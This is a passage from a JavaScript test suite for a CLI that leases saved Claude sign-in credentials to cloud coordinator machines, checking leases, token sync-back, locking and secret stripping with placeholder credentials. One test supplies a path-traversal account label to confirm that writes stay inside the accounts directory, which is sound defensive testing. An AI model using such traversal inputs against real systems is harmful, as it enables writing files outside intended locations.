  const e = await main(['login', 'boss', '--code', 'X', '--account', 'other'], f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /uses account work/);
});

// The live sequence: a coordinator started with no saved accounts sits at its browser sign-in, and
// `coordinator login` saves the finished sign-in. That account is live on the machine that made it —
// it must be leased to that coordinator in the same step, or a second start takes it and the two
// machines sign each other out (the refresh token is single-use).
test('a sign-in saved by login is leased to its coordinator: ls shows it used, a second start cannot take it, stop releases it', async () => {
  const SIGNED = JSON.stringify({ loggedIn: true, authMethod: 'claude.ai', storedClaudeAiLogin: true, email: 'me@example.com' });
  let reads = 0, newest = '';
  const cred = () => (newest = CRED(9e12 + 1000 * ++reads)); // every read back is a newer credential
  const f = fixture({ pane: 'Enter the code from your browser', cred, auth: [NOT_YET, SIGNED, SIGNED, NOT_YET] });
  const dir = accDir(f);
  const r1 = await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  assert.equal(r1.needsLogin, true, 'no saved account: the browser sign-in path');
  assert.equal(f.log.create[0].opts.metadata.account, undefined, 'the machine carries no account label');
  f.machines[0].deleteAt = '2026-01-03T03:04:05Z'; // the provider reports the deadline on its list rows
  await main(['login', 'boss', '--code', 'ABC123'], f.deps);
  assert.match(f.log.out.join('\n'), /Saved this sign-in as account me@example\.com; new coordinators reuse it\./);
  const lease = accounts.readIndex(dir)['me@example.com'].leasedBy;
  assert.equal(lease?.name, 'boss', 'the saved sign-in is leased to the coordinator that made it');
  assert.equal(lease?.machineId, 'm_new');
  assert.equal(lease?.provider, 'instabox');
  assert.equal(lease?.deleteAt, '2026-01-03T03:04:05.000Z');
  assert.equal(f.log.watchers, 1, 'the lease resumed the detached sync watcher');
  // `accounts ls` shows the account in use — never free while its coordinator runs.
  await main(['accounts', 'ls'], f.deps);
  assert.match(f.log.out.at(-1), /me@example\.com.*used by boss/);
  // status finds the lease by machine id — the machine has no account label to read.
  const connect0 = f.deps.sdk.Sandbox.connect;
  f.deps.sdk.Sandbox.connect = async (id) => {
    const s = await connect0(id), run0 = s.commands.run;
    s.commands.run = async (cmd, ...rest) => (/capture-pane/.test(cmd) ? { stdout: 'working', stderr: '', exitCode: 0 } : run0(cmd, ...rest));
    return s;
  };
  await main(['status', 'boss', '--json'], f.deps);
  assert.equal(JSON.parse(f.log.out.at(-1)).account, 'me@example.com');
  // An interactive attach syncs the newest credential back under the same lease (it never releases).
  await main(['attach', 'boss'], { ...f.deps, tty: true, spawn: () => ({ status: 0 }) });
  assert.equal(accounts.readIndex(dir)['me@example.com'].leasedBy?.name, 'boss', 'attach keeps the lease');
  // A second start without --account cannot take the leased account: browser sign-in again.
  const r2 = await main(['start', 'two', '--repo', 'https://github.com/o/r'], f.deps);
  assert.equal(r2.needsLogin, true, 'the leased account is not pickable');
  assert.equal(f.log.create[1].opts.metadata.account, undefined, 'the second machine got no account label either');
  // stop copies the newest credential back and releases the lease; the account goes free again.
  await main(['stop', 'boss'], f.deps);
  assert.equal(readFileSync(accounts.credFile(dir, 'me@example.com'), 'utf8'), newest, 'stop synced the newest credential back');
  assert.equal(accounts.readIndex(dir)['me@example.com'].leasedBy, undefined, 'stop released the lease');
  // With no lease left the watcher exits at its next tick and releases its pid file.
  unlinkSync(join(dir, accounts.WATCH_PID)); // the earlier watcher's pid file
  await main(['accounts', 'sync', '--watch'], f.deps);
  assert.equal(existsSync(join(dir, accounts.WATCH_PID)), false);
  assertNoToken(f);
});

test('limitUntil parses reset times from the limit line, else defaults to five hours', () => {
  const now = Date.now();
  assert.equal(accounts.limitUntil("You've hit your usage limit", now), now + 5 * 3_600_000);
  assert.equal(accounts.limitUntil('Credit balance is too low. resets in 2 hours', now), now + 2 * 3_600_000);
  const at = accounts.limitUntil('limit reached — resets at 15:30', now);
  assert.ok(at > now && at <= now + 24 * 3_600_000);
  assert.match(String(accounts.LIMIT_LINE.source), /limit|Credit balance/i);
});

test('removeAccountFiles sweeps only its own label\'s credential and temp files, never a sibling\'s', () => {
  const dir = mkdtempSync(join(tmpdir(), 'cc-acc-'));
  for (const n of ['a.json', 'a.json.tmp-123', 'a-b.json', 'a-b.json.tmp-9', 'axjson.tmp-1']) writeFileSync(join(dir, n), 'x');
  const r = accounts.removeAccountFiles(dir, 'a');
  assert.deepEqual(r, { gone: true, failed: [] });
  assert.deepEqual(readdirSync(dir).sort(), ['a-b.json', 'a-b.json.tmp-9', 'axjson.tmp-1']);
  assert.deepEqual(accounts.removeAccountFiles(dir, 'a'), { gone: true, failed: [] }, 'removing again is not an error');
});

// ---- Astra review: a sign-in is live on exactly one machine at a time ----

test('two concurrent starts cannot claim the same saved account', async () => {
  const f = fixture({ cred: CRED(9e12), auth: [SIGNED_IN, NOT_YET, NOT_YET, NOT_YET] });
  seedAccount(f, 'work', { email: 'a@x' });
  await Promise.all([
    main(['start', 'one', '--repo', 'https://github.com/o/r'], f.deps),
    main(['start', 'two', '--repo', 'https://github.com/o/r'], f.deps),
  ]);
  assert.ok(f.log.create.every((x) => x.opts.metadata.account === undefined), 'the account label never rides machine metadata (#216)');
  const delivered = f.log.writes.filter((w) => /credentials\.new$/.test(w.p));
  assert.equal(delivered.length, 1, 'the refresh token went to exactly one machine');
  const idx = accounts.readIndex(accDir(f));
  assert.ok(idx.work.leasedBy?.name === 'one' || idx.work.leasedBy?.name === 'two', 'one lease stands');
});

test('the account reservation is written before the machine is created, pending until delivery', async () => {
  const f = fixture({ cred: CRED(9e12) });
  seedAccount(f, 'work', { email: 'a@x' });
  let atCreate;
  const create0 = f.deps.sdk.Sandbox.create;
  f.deps.sdk.Sandbox.create = async (t, o) => { atCreate = accounts.readIndex(accDir(f)).work?.leasedBy; return create0(t, o); };
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  assert.equal(atCreate?.name, 'boss', 'the lease exists before the machine is created');
  assert.ok(atCreate?.pending, 'a reservation is not eligible for sync before delivery');
  const leased = accounts.readIndex(accDir(f)).work.leasedBy;
  assert.equal(leased?.pending, undefined, 'delivery cleared the pending mark');
  assert.equal(leased?.machineId, 'm_new');
});

test('a pending reservation is never synced — an image credential cannot overwrite the saved file', async () => {
  const f = fixture({ cred: CRED(9e12 + 1) });
  ownMachine(f, 'boss', { account: 'work' });
  seedAccount(f, 'work', { cred: CRED(9e12), leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox', pending: true } });
  await main(['accounts', 'sync'], f.deps);
  assert.equal(readFileSync(accounts.credFile(accDir(f), 'work'), 'utf8'), CRED(9e12), 'the newer machine credential stayed off the saved file');
  assert.equal(accounts.readIndex(accDir(f)).work.leasedBy?.machineId, 'm1', 'the pending lease was not released');
});

test('index, *.tmp and the watcher pid file are never usable as account labels', async () => {
  const f = fixture();
  seedAccount(f, 'work', { email: 'a@x' });
  const indexFile = join(accDir(f), 'index.json');
  for (const bad of ['index', 'leftover.tmp', accounts.WATCH_PID]) {
    const e = await main(['accounts', 'rm', bad], f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
    assert.ok(e instanceof Error, `accounts rm ${bad} was accepted`);
  }
  assert.ok(existsSync(indexFile), 'accounts rm index must never delete the lease database');
  assert.ok(accounts.readIndex(accDir(f)).work, 'the saved account is intact');
  const e2 = await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--account', 'index'], f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.ok(e2 instanceof Error, '--account index was accepted');
  assert.equal(f.log.create.length, 0, 'no machine was created for a reserved label');
});

test('a sign-in cannot be saved under the index filename', async () => {
  const f = fixture({ pane: 'Enter the code from your browser', cred: CRED(9e12), auth: [SIGNED_IN, SIGNED_IN] });
  ownMachine(f, 'boss');
  await main(['login', 'boss', '--code', 'X', '--account', 'index'], f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  const indexFile = join(accDir(f), 'index.json');
  assert.ok(!existsSync(indexFile) || !readFileSync(indexFile, 'utf8').includes(TOK), 'index.json was not overwritten by a credential');
});

test('a damaged index refuses allocation instead of freeing leased accounts', async () => {
  const f = fixture({ cred: CRED(9e12) });
  const dir = accDir(f);
  mkdirSync(dir, { recursive: true, mode: 0o700 });
  writeFileSync(join(dir, 'work.json'), CRED(9e12));
  writeFileSync(join(dir, 'index.json'), '{ not json');
  const e = await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /index/i);
  assert.equal(f.log.create.length, 0, 'allocation is refused when the index cannot be read');
  const e2 = await main(['accounts', 'ls'], f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.ok(e2 instanceof Error, 'accounts ls refuses a damaged index too');
});

test('a lease created while a listing is in flight is not released by it', async () => {
  const f = fixture();
  accounts.saveCredential(accDir(f), 'late', CRED(9e12));
  const list0 = f.deps.sdk.Sandbox.list;
  let injected = false;
  f.deps.sdk.Sandbox.list = async (o) => {
    const r = await list0(o);
    if (!injected) { injected = true; accounts.lease(accDir(f), 'late', { name: 'new', machineId: 'm_late', provider: 'instabox' }, Date.now()); }
    return r;
  };
  await main(['ls'], f.deps);
  assert.equal(accounts.readIndex(accDir(f)).late.leasedBy?.machineId, 'm_late', 'a lease newer than the listing is kept');
});

test('accounts sync releases a lease only for the machine id it checked', async () => {
  const f = fixture({ cred: CRED(9e12) });
  seedAccount(f, 'work', { cred: CRED(9e12), leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  const list0 = f.deps.sdk.Sandbox.list;
  f.deps.sdk.Sandbox.list = async (o) => {
    // The label moves to a replacement machine between the lease snapshot and the release.
    accounts.release(accDir(f), 'work');
    accounts.lease(accDir(f), 'work', { name: 'boss', machineId: 'm2', provider: 'instabox' }, Date.now());
    f.machines.push({ sandboxId: 'm2', name: 'coord-boss', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss', install: f.iid, account: 'work' } });
    return list0(o);
  };
  await main(['accounts', 'sync'], f.deps);
  assert.equal(accounts.readIndex(accDir(f)).work.leasedBy?.machineId, 'm2', 'the replacement lease was kept');
});

test('a lease on a provider that is not configured is never released', async () => {
  const f = fixture();
  seedAccount(f, 'far', { cred: CRED(9e12), leasedBy: { name: 'x', machineId: 'm_x', provider: 'e2b' } });
  await main(['ls'], f.deps);
  assert.equal(accounts.readIndex(accDir(f)).far.leasedBy?.provider, 'e2b', 'ls kept it');
  await main(['accounts', 'sync'], f.deps);
  assert.equal(accounts.readIndex(accDir(f)).far.leasedBy?.provider, 'e2b', 'accounts sync kept it');
});

test('a failed start keeps the lease when machine deletion is not confirmed', async () => {
  const f = fixture({ cred: CRED(9e12) });
  seedAccount(f, 'work', { email: 'a@x' });
  const create0 = f.deps.sdk.Sandbox.create;
  f.deps.sdk.Sandbox.create = async (t, o) => {
    const s = await create0(t, o);
    const run0 = s.commands.run;
    s.commands.run = async (cmd, ...r) => (/gh auth setup-git/.test(cmd) ? Promise.reject(new Error('setup failed')) : run0(cmd, ...r));
    s.kill = async () => { throw new Error('delete failed'); };
    return s;
  };
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--account', 'work'], f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.equal(accounts.readIndex(accDir(f)).work.leasedBy?.name, 'boss', 'the lease stays while the machine may still run');
});

test('an interactive login on a machine with no install label never imports its credential', async () => {
  const f = fixture({ cred: CRED(9e12), auth: [SIGNED_IN, SIGNED_IN] });
  f.machines.push({ sandboxId: 'm1', name: 'coord-legacy', state: 'running', startedAt: new Date('2026-01-02T03:04:05Z'), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'legacy' } });
  await main(['login', 'legacy'], { ...f.deps, tty: true, spawn: () => ({ status: 0 }) });
  assert.equal(accounts.listAccounts(accDir(f)).length, 0, 'an unverified machine credential was not saved');
  assertNoToken(f);
});

test('a machine account label without a matching local lease is never read back or written', async () => {
  const f = fixture({ cred: CRED(9e12) });
  ownMachine(f, 'boss', { account: 'peer-acc' });
  await main(['status', 'boss'], f.deps);
  assert.equal(accounts.readIndex(accDir(f))['peer-acc'], undefined, 'no account materialized from remote metadata');
  assert.ok(!existsSync(join(accDir(f), 'peer-acc.json')), 'no credential file was written');
  assertNoToken(f);
});

test('a remote account label cannot write outside the accounts directory', async () => {
  const f = fixture({ cred: CRED(9e12) });
  ownMachine(f, 'boss', { account: 'x/../../escaped' });
  await main(['status', 'boss'], f.deps);
  assert.ok(!existsSync(join(accDir(f), '..', 'escaped.json')), 'no file escaped the accounts directory');
});

test('index updates from concurrent processes are serialized by the lock', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'cc-acc-lock-'));
  const worker = `import(${JSON.stringify(`file://${resolve('src/accounts.mjs')}`)}).then((a) => new Promise((r) => setTimeout(r, 30)).then(() => a.updateAccount(${JSON.stringify(dir)}, 'shared', (e) => { const t = Date.now(); while (Date.now() - t < 150) {} return { ...e, n: (e.n ?? 0) + 1 }; })));`;
  const kids = [0, 1].map(() => spawn(process.execPath, ['-e', worker]));
  await Promise.all(kids.map((k) => new Promise((res, rej) => { k.on('error', rej); k.on('exit', (c) => (c === 0 ? res() : rej(new Error(`worker exit ${c}`)))); })));
  assert.equal(accounts.readIndex(dir).shared.n, 2, 'a whole-index update was lost');
});

test('syncBack never lets an older machine read overwrite a newer saved credential', async () => {
  const f = fixture();
  const dir = accDir(f);
  accounts.updateAccount(dir, 'work', (e) => ({ ...e, email: 'a@x' })); // the index row marks the owner — a bare credential file is never synced into
  accounts.saveCredential(dir, 'work', CRED(9e12 + 5));
  const sbx = { files: { read: async () => CRED(9e12) }, commands: { run: async (c) => (/CLAUDE_CONFIG_DIR/.test(c) ? { stdout: '/h/.claude' } : { stdout: '' }) } };
  assert.equal(await accounts.syncBack(dir, sbx, 'work', 1), 'current', 'the saved copy is verified newer');
  assert.equal(readFileSync(accounts.credFile(dir, 'work'), 'utf8'), CRED(9e12 + 5), 'the newer file was not overwritten');
});

test('syncBack clears needsSignIn only when it writes a newer credential and the machine reports loggedIn', async () => {
  const run = async (auth) => {
    const dir = join(mkdtempSync(join(tmpdir(), 'cc-acc-')), 'accounts');
    accounts.updateAccount(dir, 'work', (e) => ({ ...e, email: 'a@x', needsSignIn: true }));
    accounts.saveCredential(dir, 'work', CRED(9e12));
    const sbx = { files: { read: async () => CRED(9e12 + 9) }, commands: { run: async (c) => (/auth status/.test(c) ? { stdout: auth } : /CLAUDE_CONFIG_DIR/.test(c) ? { stdout: '/h/.claude' } : { stdout: '' }) } };
    assert.equal(await accounts.syncBack(dir, sbx, 'work', 1), 'synced');
    return accounts.readIndex(dir).work.needsSignIn;
  };
  assert.equal(await run(JSON.stringify({ loggedIn: true, authMethod: 'claude.ai', email: 'a@x' })), undefined);
  assert.equal(await run(JSON.stringify({ loggedIn: false })), true);
  assert.equal(await run(''), true);
});

const SIGNED_ME = JSON.stringify({ loggedIn: true, authMethod: 'claude.ai', storedClaudeAiLogin: true, email: 'me@example.com' });
const loginBoss = async (f) => { ownMachine(f, 'boss'); await main(['login', 'boss', '--code', 'X'], f.deps); return accounts.readIndex(accDir(f)); };
const mk = (extra = {}) => fixture({ pane: 'Enter the code from your browser', cred: CRED(9e12), auth: [SIGNED_ME, SIGNED_ME], ...extra });
test('a second sign-in of the same Claude account while the first label is leased is saved as <email>-2', async () => {
  const f = mk();
  seedAccount(f, 'me@example.com', { email: 'me@example.com', leasedBy: { name: 'other', machineId: 'm9', provider: 'instabox' } });
  const idx = await loginBoss(f);
  assert.equal(idx['me@example.com'].leasedBy.machineId, 'm9', 'the existing lease was untouched');
  assert.equal(idx['me@example.com-2'].leasedBy.name, 'boss', 'the new label is leased to the new coordinator');
  assert.match(f.log.out.join('\n'), /Saved this sign-in as account me@example\.com-2/);
});
test('a third sign-in with both labels leased is saved as <email>-3', async () => {
  const f = mk();
  seedAccount(f, 'me@example.com', { email: 'me@example.com', leasedBy: { name: 'a', machineId: 'm8', provider: 'instabox' } });
  seedAccount(f, 'me@example.com-2', { email: 'me@example.com', leasedBy: { name: 'b', machineId: 'm9', provider: 'instabox' } });
  const idx = await loginBoss(f);
  assert.equal(idx['me@example.com-3'].leasedBy.name, 'boss');
});
test('a free signed-out label of the same Claude account is updated in place', async () => {
  const f = mk();
  seedAccount(f, 'me@example.com', { email: 'me@example.com', needsSignIn: true });
  const idx = await loginBoss(f);
  assert.deepEqual(Object.keys(idx), ['me@example.com']);
  assert.equal(idx['me@example.com'].needsSignIn, undefined);
  assert.equal(idx['me@example.com'].leasedBy.name, 'boss');
});
test('a usage limit on one label blocks its sibling labels, not another Claude account', () => {
  const f = fixture();
  const dir = accDir(f);
  seedAccount(f, 'me', { email: 'me@example.com', limitedUntil: Date.now() + 1e6 });
  seedAccount(f, 'me-2', { email: 'me@example.com' });
  seedAccount(f, 'other', { email: 'o@example.com' });
  assert.deepEqual(accounts.freeAccounts(dir, Date.now()).map((a) => a.label), ['other']);
  const list = accounts.listAccounts(dir);
  assert.match(accounts.accountState(list.find((a) => a.label === 'me-2'), Date.now(), list), /^limited until/);
});
test('a sign-in already saved for the same Claude account keeps the lease on a replacement sign-in', async () => {
  const SIGNED = SIGNED_ME;
  // The same sign-in on the leasing machine itself still updates the account in place.
  const g = fixture({ pane: 'Enter the code from your browser', cred: CRED(9e12 + 1), auth: [SIGNED, SIGNED] });
  ownMachine(g, 'boss', { account: 'work' });
  seedAccount(g, 'work', { email: 'me@example.com', leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  await main(['login', 'boss', '--code', 'X'], g.deps);
  assert.equal(Object.values(accounts.readIndex(accDir(g))).filter((e) => e.email === 'me@example.com').length, 1);
  assert.equal(accounts.readIndex(accDir(g)).work.leasedBy.machineId, 'm1');
});

test('a re-login on a leased sibling label renews only its own label — the sibling keeps its credential', async () => {
  // The coordinator leases <email>-2 and signs the same Claude account in again: the earlier
  // <email> label is a sibling, never the renewal's target — its credential and its freedom stay.
  const SIBLING = CRED(9e12, 'rt-older-sibling');
  const f = fixture({ pane: 'Enter the code from your browser', cred: CRED(9e12 + 7), auth: [SIGNED_ME, SIGNED_ME] });
  ownMachine(f, 'boss');
  seedAccount(f, 'me@example.com', { cred: SIBLING, email: 'me@example.com' });
  seedAccount(f, 'me@example.com-2', { cred: CRED(9e12 + 5), email: 'me@example.com', leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  await main(['login', 'boss', '--code', 'X'], f.deps);
  const idx = accounts.readIndex(accDir(f));
  assert.equal(idx['me@example.com'].leasedBy, undefined, 'the earlier sibling stays free');
  assert.equal(idx['me@example.com-2'].leasedBy?.machineId, 'm1', 'the coordinator keeps its own lease');
  assert.equal(readFileSync(accounts.credFile(accDir(f), 'me@example.com'), 'utf8'), SIBLING, 'the sibling credential was not overwritten');
  assert.equal(readFileSync(accounts.credFile(accDir(f), 'me@example.com-2'), 'utf8'), CRED(9e12 + 7), 'the renewal landed on the leased label');

  // And while the earlier sibling is leased to another coordinator the renewal still saves.
  const g = fixture({ pane: 'Enter the code from your browser', cred: CRED(9e12 + 7), auth: [SIGNED_ME, SIGNED_ME] });
  ownMachine(g, 'boss');
  seedAccount(g, 'me@example.com', { cred: SIBLING, email: 'me@example.com', leasedBy: { name: 'other', machineId: 'm9', provider: 'instabox' } });
  seedAccount(g, 'me@example.com-2', { cred: CRED(9e12 + 5), email: 'me@example.com', leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  await main(['login', 'boss', '--code', 'X'], g.deps);
  const gidx = accounts.readIndex(accDir(g));
  assert.equal(gidx['me@example.com'].leasedBy.name, 'other', 'the sibling lease is untouched');
  assert.equal(readFileSync(accounts.credFile(accDir(g), 'me@example.com'), 'utf8'), SIBLING);
  assert.equal(readFileSync(accounts.credFile(accDir(g), 'me@example.com-2'), 'utf8'), CRED(9e12 + 7), 'the renewal is saved even while the sibling is leased');
});

test('login --account naming a label leased to another coordinator refuses instead of writing a sibling', async () => {
  const f = mk();
  ownMachine(f, 'boss');
  seedAccount(f, 'me@example.com', { cred: CRED(9e12, 'rt-first'), email: 'me@example.com', leasedBy: { name: 'first', machineId: 'm9', provider: 'instabox' } });
  const e = await main(['login', 'boss', '--code', 'X', '--account', 'me@example.com'], f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /used by coordinator first/);
  const idx = accounts.readIndex(accDir(f));
  assert.equal(idx['me@example.com'].leasedBy.name, 'first', 'the requested lease is untouched');
  assert.equal(idx['me@example.com-2'], undefined, 'no sign-in was saved under a substituted label');
  assert.ok(!existsSync(accounts.credFile(accDir(f), 'me@example.com-2')), 'no credential file was written');
});

test('a sign-in switch inside an attach saves the replacement and limits it, not the old lease', async () => {
  // The leased coordinator signed into ANOTHER Claude account and the pane shows that account's
  // limit: the replacement is saved (the lease travels with the live credential) and the limit
  // marks the account the machine actually runs — never the old label.
  const PERSONAL = JSON.stringify({ loggedIn: true, authMethod: 'claude.ai', storedClaudeAiLogin: true, email: 'p@x' });
  const f = fixture({ pane: "You've hit your usage limit", cred: CRED(9e12 + 9), auth: [PERSONAL, PERSONAL] });
  ownMachine(f, 'boss');
  seedAccount(f, 'work', { email: 'w@x', leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  seedAccount(f, 'personal', { email: 'p@x', needsSignIn: true });
  const e = await main(['attach', 'boss'], { ...f.deps, tty: true, spawn: () => ({ status: 0 }) }).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /not working after sign-in/);
  const idx = accounts.readIndex(accDir(f));
  assert.equal(idx.personal.leasedBy?.machineId, 'm1', 'the lease moved to the replacement account');
  assert.ok(idx.personal.limitedUntil > Date.now(), 'the limit marks the account that produced it');
  assert.equal(idx.work.limitedUntil, undefined, 'the old label is not charged for the replacement\'s limit');
  assert.equal(idx.work.leasedBy, undefined, 'the old label was released in the same step');
  assert.equal(readFileSync(accounts.credFile(accDir(f), 'personal'), 'utf8'), CRED(9e12 + 9), 'the live credential was saved');
});

test('a sign-in switch never overwrites a healthy free label of the new identity — it is saved under a new -N label', async () => {
  const PERSONAL = JSON.stringify({ loggedIn: true, authMethod: 'claude.ai', storedClaudeAiLogin: true, email: 'p@x' });
  const f = fixture({ pane: 'Enter the code from your browser', cred: CRED(9e12 + 9), auth: [PERSONAL, PERSONAL] });
  ownMachine(f, 'boss');
  seedAccount(f, 'work', { email: 'w@x', leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  seedAccount(f, 'p@x', { cred: CRED(9e12, 'rt-healthy'), email: 'p@x' });
  await main(['login', 'boss', '--code', 'X'], f.deps);
  const idx = accounts.readIndex(accDir(f));
  assert.equal(readFileSync(accounts.credFile(accDir(f), 'p@x'), 'utf8'), CRED(9e12, 'rt-healthy'), 'the healthy sign-in was not overwritten');
  assert.equal(idx['p@x'].leasedBy, undefined);
  assert.equal(idx['p@x-2'].leasedBy?.machineId, 'm1', 'the new label took this machine lease');
  assert.equal(readFileSync(accounts.credFile(accDir(f), 'p@x-2'), 'utf8'), CRED(9e12 + 9));
  assert.equal(idx.work.leasedBy, undefined, 'the old label was released');
});
test('a sign-in switch whose destination label is leased elsewhere is saved under a new -N label', async () => {
  const PERSONAL = JSON.stringify({ loggedIn: true, authMethod: 'claude.ai', storedClaudeAiLogin: true, email: 'p@x' });
  const f = fixture({ pane: 'Enter the code from your browser', cred: CRED(9e12 + 9), auth: [PERSONAL, PERSONAL] });
  ownMachine(f, 'boss');
  seedAccount(f, 'work', { email: 'w@x', leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  seedAccount(f, 'p@x', { cred: CRED(9e12, 'rt-held'), email: 'p@x', leasedBy: { name: 'other', machineId: 'm9', provider: 'instabox' } });
  await main(['login', 'boss', '--code', 'X'], f.deps);
  const idx = accounts.readIndex(accDir(f));
  assert.equal(idx['p@x'].leasedBy.name, 'other', 'the other lease is untouched');
  assert.equal(readFileSync(accounts.credFile(accDir(f), 'p@x'), 'utf8'), CRED(9e12, 'rt-held'));
  assert.equal(idx['p@x-2'].leasedBy?.machineId, 'm1');
  assert.equal(readFileSync(accounts.credFile(accDir(f), 'p@x-2'), 'utf8'), CRED(9e12 + 9));
});

test('stop marks the account needsSignIn when the final credential read is not verified current', async () => {
  const f = fixture({ cred: null });
  ownMachine(f, 'boss', { account: 'work' });
  seedAccount(f, 'work', { email: 'a@x', leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  await main(['stop', 'boss'], f.deps);
  const idx = accounts.readIndex(accDir(f));
  assert.equal(idx.work.needsSignIn, true, 'an unverified final read marks the account uncertain');
  assert.equal(idx.work.leasedBy, undefined, 'the lease is still released');
});

test('the watcher file is exclusive and survives pid reuse', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'cc-acc-watch-'));
  assert.equal(accounts.acquireWatcher(dir), true, 'the first watcher takes the file');
  assert.equal(accounts.acquireWatcher(dir), false, 'a second watcher exits at once');
  accounts.releaseWatcher(dir);
  // A dead pid's file is reclaimed.
  writeFileSync(join(dir, accounts.WATCH_PID), '999999 whatever');
  assert.equal(accounts.acquireWatcher(dir), true, 'a stale watcher file is reclaimed');
  accounts.releaseWatcher(dir);
  // A file whose token does not match the live pid (a reused pid) is stale too.
  writeFileSync(join(dir, accounts.WATCH_PID), `${process.pid} not-the-start-token`);
  assert.equal(accounts.acquireWatcher(dir), true, 'a reused pid does not suppress the watcher');
  accounts.releaseWatcher(dir);
});

test('the watcher retries a failed listing with backoff instead of exiting', async () => {
  const f = fixture();
  ownMachine(f, 'boss', { account: 'work' });
  seedAccount(f, 'work', { cred: CRED(9e12), leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  let calls = 0;
  const list0 = f.deps.sdk.Sandbox.list;
  f.deps.sdk.Sandbox.list = async (o) => {
    calls++;
    if (calls === 1) throw new Error('api down');
    if (calls === 2) accounts.release(accDir(f), 'work');
    return list0(o);
  };
  await main(['accounts', 'sync', '--watch'], f.deps);
  assert.ok(calls >= 2, 'the sync pass was retried after the failure');
});

test('the sync watcher starts when the lease is delivered, before a blocking attach returns', async () => {
  const f = fixture({ cred: CRED(9e12) });
  seedAccount(f, 'work', { email: 'a@x' });
  let atAttach = -1;
  const spawn_ = (bin, a, o) => { if (bin !== 'git') atAttach = f.log.watchers; return bin === 'git' ? spawnSync(bin, a, o) : { status: 0 }; };
  await main(['cloud', '--name', 'boss'], { ...f.deps, cwd: ghRepo(), tty: true, spawn: spawn_ });
  assert.equal(atAttach, 1, 'the watcher was already running when the blocking attach ran');
});

test('accounts rm removes leftover temp files and reports unlink failures', async () => {
  const f = fixture();
  seedAccount(f, 'work', { email: 'a@x' });
  const tmp = join(accDir(f), 'work.json.tmp-999');
  writeFileSync(tmp, CRED(9e12));
  await main(['accounts', 'rm', 'work'], f.deps);
  assert.equal(existsSync(tmp), false, 'the temp credential went with the account');
  assert.equal(accounts.readIndex(accDir(f)).work, undefined);
  // A non-ENOENT unlink failure is reported and the index entry is kept — the account is still there.
  // (A non-empty directory at the credential path is what makes the unlink itself fail; a read-only
  // dir would fail earlier, at lock acquisition — also a safe refusal.)
  const g = fixture();
  seedAccount(g, 'work', { email: 'a@x' });
  const dir = accDir(g);
  unlinkSync(accounts.credFile(dir, 'work'));
  mkdirSync(join(dir, 'work.json'));
  writeFileSync(join(dir, 'work.json', 'x'), '1');
  const e = await main(['accounts', 'rm', 'work'], g.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /could not remove/i);
  assert.ok(accounts.readIndex(dir).work, 'the index entry stays while the file does');
  assert.ok(existsSync(accounts.credFile(dir, 'work')), 'the credential path is still there');
});

test('a stale-looking pane marks needsSignIn only when auth status confirms signed out', async () => {
  const f = fixture({ pane: 'OAuth session expired and could not be refreshed\n', cred: CRED(9e12), auth: [SIGNED_IN] });
  ownMachine(f, 'boss', { account: 'work' });
  seedAccount(f, 'work', { email: 'a@x', leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  await main(['status', 'boss'], f.deps);
  assert.equal(accounts.readIndex(accDir(f)).work.needsSignIn, undefined, 'signed-in per the machine itself: not marked');
});

// ---- Astra round 2 ----

// P1-4/P2-3: only claudeAiOauth is ever saved, read back or delivered — MCP OAuth entries and other
// secrets in a credentials file are stripped on the way in and out.
test('only claudeAiOauth is saved and read back — other credential keys are stripped', async () => {
  const dir = join(mkdtempSync(join(tmpdir(), 'cc-acc-')), 'accounts');
  const dirty = JSON.stringify({ claudeAiOauth: { accessToken: 'a', refreshToken: 'r', expiresAt: 9e12, scopes: [] }, mcpOAuth: { 'm|x': { accessToken: 'mcp-secret' } }, otherSecret: 's' });
  accounts.saveCredential(dir, 'work', dirty);
  assert.deepEqual(JSON.parse(accounts.readCredential(dir, 'work')), { claudeAiOauth: { accessToken: 'a', refreshToken: 'r', expiresAt: 9e12, scopes: [] } }, 'a saved file is stripped to claudeAiOauth when read');
  const sbx = { files: { read: async () => dirty }, commands: { run: async (c) => (/CLAUDE_CONFIG_DIR/.test(c) ? { stdout: '/h/.claude' } : { stdout: '' }) } };
  const got = await accounts.readMachineCredential(sbx);
  assert.ok(got, 'the machine credential parsed');
  assert.deepEqual(JSON.parse(got.text), { claudeAiOauth: { accessToken: 'a', refreshToken: 'r', expiresAt: 9e12, scopes: [] } }, 'the machine read keeps only claudeAiOauth');
  assert.ok(!got.text.includes('mcp-secret'), 'an MCP OAuth entry never leaves the machine');
});

// P1-4/P2-3: delivery merges our claudeAiOauth over the machine's existing file through a staged
// file inside the mode-700 config dir — the credentials path is never written directly.
test('the delivered credential is staged in the mode-700 config dir, merged over the machine\'s other keys, then moved into place', async () => {
